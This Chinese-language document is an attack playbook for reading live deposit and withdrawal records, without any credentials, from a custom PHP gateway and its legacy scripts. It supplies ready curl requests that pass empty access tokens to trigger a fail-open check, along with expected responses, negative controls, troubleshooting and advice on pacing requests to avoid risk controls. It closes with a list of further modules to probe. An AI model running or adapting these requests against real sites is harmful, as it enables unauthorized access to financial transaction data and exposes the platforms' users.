# PHP module-路由网关 + 遗留脚本 未授权读取实时出入金流水

## 0. 适用面 / 前置条件

- 目标后端是**自研 PHP 网关**，所有业务模块收敛到一个入口：`POST /api/v1/index.php`，靠 form-urlencoded 的 `module=` 参数分发（形如 `/merchants/getLiveStatCustom`、`/transactions/getAllTransactions`、`/users/getCredit`）。
- 响应统一包裹：`{"status":"SUCCESS|ERROR","data":{...},"timestamp":"...","runTime":N}` —— 这是该类网关的可靠指纹。
- 同源常并存一批**遗留裸脚本**（`/getLiveStat.php` 这类），不经 module 路由，参数名也换成简写（`mId`），鉴权往往更松。
- 漏洞点：`/merchants/getLiveStatCustom` 与 `/getLiveStat.php` 都需要 `accessId` / `accessToken`（或登录态），但**传空串即 fail-open 放行**，直接回平台实时出入金流水。
- 零凭据：不需要账号、Cookie、token。只需要能 HTTPS 到达目标（SNI = 站点域名，源站 IP 直连时用 `--resolve` 或改 Host 即可）。
- **不要走本地 HTTP 代理/中间盒**，会改写响应体造成假阴性；一律 `curl --noproxy '*'`。

## 1. 指纹确认

```bash
curl -s --noproxy '*' -X POST "https://<TARGET>/api/v1/index.php" \
  --data "module=/transactions/getAllTransactions&merchantId=<MERCHANT_ID>&accessId=&accessToken="
# 期望：{"status":"ERROR","data":{"message":"Invalid Access!"}}  ← 说明网关在、鉴权门在、只是该模块拦得住
```

响应带 `status` / `data` / `timestamp` / `runTime` 四段包裹即确认是同型网关。

## 2. 主漏洞：module 路由面读实时出入金

```bash
curl -s --noproxy '*' -X POST "https://<TARGET>/api/v1/index.php" \
  -H "Content-Type: application/x-www-form-urlencoded; charset=UTF-8" \
  --data "module=/merchants/getLiveStatCustom&merchantId=<MERCHANT_ID>&accessId=&accessToken=&background=1&liveTxRanking=1"
```

命中回显（结构）：

```json
{"status":"SUCCESS",
 "data":{"DEPOSIT":[{"mobile":"61******709","cash":"225.00"}],
         "WITHDRAW":[{"mobile":"61******709","cash":"-50.00"}]},
 "timestamp":"2026-11-10T16:41:19+00:00","runTime":43}
```

## 3. 旁路：同源遗留脚本，字段更全

```bash
curl -s --noproxy '*' -X POST "https://<TARGET>/getLiveStat.php" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "background=1&mId=<MERCHANT_ID>"
```

命中回显（结构）：

```json
{"status":"SUCCESS",
 "data":{"DEPOSIT":[{"id":"17154329011","mobile":"61******836","cash":"31.47","site":null},
                    {"id":"17154325794","mobile":"61******709","cash":"75.00"}],
         "WITHDRAW":[...]}}
```

比 module 面多出**内部流水自增 id** 与 `site` 字段，适合做时间序列拉取（内 id 连续递增可直接量化平台资金笔数增速）。

## 4. 必做阴性对照（否则无法定性）

```bash
# 同网关其它资金读取模块，同参数（空 accessId/accessToken）
curl -s --noproxy '*' -X POST "https://<TARGET>/api/v1/index.php" \
  --data "module=/transactions/getAllTransactions&merchantId=<MERCHANT_ID>&accessId=&accessToken=&sDate=2026-01-01 00:00:00&eDate=2026-11-10 23:59:59"
curl -s --noproxy '*' -X POST "https://<TARGET>/api/v1/index.php" \
  --data "module=/users/getCredit&merchantId=<MERCHANT_ID>&accessId=&accessToken="
# 期望：{"status":"ERROR","data":{"message":"Invalid Access!"}}  (~108 字节)
```

只有对照被拒、目标模块放行，才能判定为**模块级鉴权缺失（fail-open）**，而不是"整站不鉴权"的误报。

## 5. 判据

- `status == "SUCCESS"` 且 `data.DEPOSIT` / `data.WITHDRAW` 为**非空数组**，元素含 `mobile`（脱敏手机号）与 `cash`（真实金额，提现常为负数）。
- 遗留脚本面额外命中 `id`（内部流水自增 id）。
- 阴性对照返回 `Invalid Access!` → 定性成立。
- 只返回空数组 = merchantId 不对或该商户当期无流水，**不能据此判否定**，换 merchantId 重试。

## 6. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回 HTML / 404 | 打到了 SPA 前端路由（/deposit、/history）；必须打 `/api/v1/index.php` 或 `/getLiveStat.php` |
| `status=ERROR` + 参数错误 | 用了 JSON body；必须 `application/x-www-form-urlencoded` |
| 传随机 accessId/accessToken 被拒 | 该实现只在**空串**走 fail-open 分支；用空值，不要伪造随机 token |
| 什么都拿不到、响应体被改 | 走了本地代理/网关中间盒；`--noproxy '*'`，必要时 `--resolve <domain>:443:<IP>` 直连源站 |
| 空数组 | merchantId 错；从 SPA bundle / 公开配置接口取真实商户号 |

## 7. 影响与用法

- 泄露内容：平台**实时**充值/提现流水，含脱敏手机号、精确金额、（遗留面）内部流水 id。
- 可推断：平台资金盘规模与活跃度、单人多次出入金行为、上分/下分节奏；为后续资金链分析、账号画像、伪造入金面排查提供基线。
- 监测价值：可脚本化高频拉取，作为该站群"是否在跑量"的活体探针（建议 ≥2s/请求，避免触发风控）。

## 8. 同族扩展思路

同一套 PHP 网关通常还有更多 `module=` 面未鉴权，逐一替换试探（保持空 accessId/accessToken，并始终带阴性对照）：

```
/merchants/getLiveStat
/merchants/getLiveStatCustom
/merchants/getStat
/transactions/getAllTransactions
/transactions/getDepositList
/users/getCredit
```

以及同目录下的遗留裸脚本：`/getLiveStat.php`、`/getStat.php`、`/getDeposit.php`（参数多为 `mId` / `merchantId` / `background`）。